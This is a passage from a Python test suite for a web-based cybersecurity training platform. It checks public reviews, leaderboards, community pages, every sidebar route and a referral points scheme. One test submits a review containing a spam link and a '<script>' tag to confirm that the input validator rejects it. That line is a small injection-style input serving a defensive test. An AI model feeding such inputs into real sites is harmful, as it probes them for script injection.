            os.environ["MAIL_WEBHOOK_URL"] = orig_webhook
        if orig_alerts_tests is None:
            os.environ.pop("OPS_ALERTS_IN_TESTS", None)
        else:
            os.environ["OPS_ALERTS_IN_TESTS"] = orig_alerts_tests
        if orig_alerts_sync is None:
            os.environ.pop("OPS_ALERTS_SYNC", None)
        else:
            os.environ["OPS_ALERTS_SYNC"] = orig_alerts_sync

    app_mod._REVIEW_RATE.clear()
    r_bad_rev = c_anon.post(
        "/api/public-reviews",
        json={"name": "Bot", "rating": 5, "message": "Check https://spam.example <script>"},
        headers={"Origin": "https://be-a-mastermind.onrender.com"},
    )
    assert r_bad_rev.status_code == 400
    r_ok_rev = c_anon.post(
        "/api/public-reviews",
        json={"name": "Rohan K.", "role": "B.Tech Cyber Student", "rating": 5, "message": "Best free browser lab for learning SQLi, SSRF and SOC phishing triage!"},
        headers={"Origin": "https://be-a-mastermind.onrender.com"},
        environ_base={"REMOTE_ADDR": "203.0.113.90"},
    )
    assert r_ok_rev.status_code == 201
    assert r_ok_rev.headers.get("Access-Control-Allow-Origin") == "https://be-a-mastermind.onrender.com"
    r_get_rev = c_anon.get("/api/public-reviews", headers={"Origin": "https://be-a-mastermind.onrender.com"})
    rev_json = r_get_rev.get_json()
    assert r_get_rev.status_code == 200 and rev_json["total_reviews"] >= 1 and rev_json["average_rating"] >= 4.5

    # 11. Certificate institutional board authority (no personal student name), Real-Student Leaderboard isolation, & 62-lab Community tagging
    cert_js = c_show.get("/static/js/certificate.js").data.decode("utf-8")
    assert "Academic Certification Board" in cert_js and "Arnab Halder" not in cert_js
    assert b"62" in c_show.get("/leaderboard").data and b"/ 20" not in c_show.get("/leaderboard").data

    c_real_lb = app_mod.app.test_client()
    tok_real = extract_csrf(c_real_lb.get("/register").data)
    c_real_lb.post(
        "/register",
        data={
            "username": "real.friend99",
            "full_name": "Real Friend",
            "email": "realfriend99@example.com",
            "password": "StrongPass@123",
            "accept_terms": "1",
            "csrf_token": tok_real,
        },
        follow_redirects=True,
    )
    login_student(c_real_lb, username="real.friend99", password="StrongPass@123")
    lb_real_html = c_real_lb.get("/leaderboard").data
    assert b"real.friend99" in lb_real_html
    assert b"arnab.showcase" not in lb_real_html and b"student.demo" not in lb_real_html
    assert b"/ 62" in lb_real_html

    comm_real_html = c_real_lb.get("/community").data
    assert b"CartKart Store (14)" in comm_real_html and b"Lab Help / Q&amp;A" in comm_real_html
    assert b"arnab.showcase" not in comm_real_html

    # Fresh-student full walkthrough audit (0 solved onboarding + every sidebar route 200 + lab-to-community Q&A filter + clean DM list)
    r_fresh_dash = c_real_lb.get("/dashboard").data
    assert b"START HERE" in r_fresh_dash and b"Capture Your Very First Flag Right Now" in r_fresh_dash
    for route in (
        "/books", "/siem", "/targets", "/exams", "/career-paths", "/leaderboard",
        "/community", "/messages", "/ctf-events", "/achievements", "/labs",
        "/labs/sql_injection", "/range/shop_price_tamper", "/siem/soc-phishing-headers",
        "/solutions", "/certificate", "/profile", "/attack-box", "/access-machine", "/search?q=ssrf",
    ):
        resp_r = c_real_lb.get(route)
        assert resp_r.status_code == 200, f"Fresh student got {resp_r.status_code} on {route}"
        assert b"Traceback" not in resp_r.data

    assert b"Ask Help / Discuss Lab" in c_real_lb.get("/labs/sql_injection").data
    assert b"Ask Help / Discuss" in c_real_lb.get("/range/shop_price_tamper").data
    assert b"Ask Help / Discuss" in c_real_lb.get("/siem/soc-phishing-headers").data
    r_qa_filter = c_real_lb.get("/community?lab=shop_invoice_ssrf&cat=Lab+Help+%2F+Q%26A")
    assert r_qa_filter.status_code == 200 and b"Showing Q&amp;A and writeups for" in r_qa_filter.data
    dm_fresh = c_real_lb.get("/messages").data
    assert b"arnab.showcase" not in dm_fresh and b"student.demo" not in dm_fresh

    # Invite Friends Referral System: friend registers via ?ref=real.friend99 -> friend gets +100 Welcome Pts & referrer gets +200 Pts
    assert b"register?ref=real.friend99" in r_fresh_dash
    c_invited = app_mod.app.test_client()
    r_ref_page = c_invited.get("/register?ref=real.friend99")
    assert b"Invited by" in r_ref_page.data and b"+100 Welcome Bonus Pts" in r_ref_page.data
    tok_inv = extract_csrf(r_ref_page.data)
    r_inv_reg = c_invited.post(
        "/register",
        data={
            "username": "invited.friend1",
            "full_name": "Invited Friend",
            "email": "invitedfriend1@example.com",
            "password": "StrongPass@123",
            "accept_terms": "1",
            "ref": "real.friend99",
            "csrf_token": tok_inv,
        },
        follow_redirects=True,
    )
    assert b"+100 Welcome Pts" in r_inv_reg.data
    assert b"+200 pts" in c_real_lb.get("/dashboard").data
    login_student(c_invited, username="invited.friend1", password="StrongPass@123")
    assert b"+100 pts" in c_invited.get("/dashboard").data























